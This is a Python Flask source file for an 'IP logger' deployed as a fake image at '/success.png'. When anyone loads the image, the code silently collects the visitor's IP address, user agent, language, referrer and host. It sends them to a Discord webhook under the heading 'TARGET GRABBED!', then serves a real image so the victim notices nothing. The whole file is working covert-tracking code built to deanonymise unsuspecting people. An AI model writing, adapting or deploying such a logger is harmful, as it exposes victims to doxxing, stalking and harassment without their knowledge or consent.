from flask import Flask, request, send_file
import requests
from datetime import datetime
import os  # Added this to fix the 404

app = Flask(__name__)

# --- CONFIGURATION ---
WEBHOOK_URL = "YOUR_DISCORD_WEBHOOK_URL_HERE" 

# FIX: This finds the absolute path to your static folder regardless of Vercel's directory
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
IMAGE_PATH = os.path.join(BASE_DIR, '..', 'static', 'success.png') 
# ---------------------

@app.route('/success.png')
def logger():
    # 1. GRAB DATA
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    user_agent = request.headers.get('User-Agent', 'Unknown')
    language = request.headers.get('Accept-Language', 'Unknown')
    referrer = request.headers.get('Referer', 'Direct/None')
    host = request.headers.get('Host', 'Unknown')
    timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')

    # 2. FORMAT DISCORD EMBED
    payload = {
        "embeds": [
            {
                "title": "🎯 TARGET GRABBED!",
                "color": 16711680, # Red
                "fields": [
                    {"name": "🌐 IP Address", "value": f"`{ip}`", "inline": False},
                    {"name": "💻 User Agent", "value": f"```{user_agent}```", "inline": False},
                    {"name": "🌍 Language", "value": f"`{language}`", "inline": True},
                    {"name": "🔗 Referrer", "value": f"`{referrer}`", "inline": True},
                    {"name": "📡 Host", "value": f"`{host}`", "inline": True},
                    {"name": "⏰ Timestamp", "value": f"`{timestamp}`", "inline": False},
                ],
                "footer": {"text": "Discord Token/IP Logger System"}
            }
        ]
    }

    # 3. SEND TO WEBHOOK
    try:
        requests.post(WEBHOOK_URL, json=payload)
    except Exception as e:
        print(f"Webhook error: {e}")

    # 4. SERVE THE IMAGE (The "Kill")
    try:
        return send_file(IMAGE_PATH, mimetype='image/png')
    except Exception:
        # Fallback: Transparent pixel to avoid 404
        return " ", 200, {'Content-Type': 'image/png'}

# Vercel needs the app object
def handler():
    return app
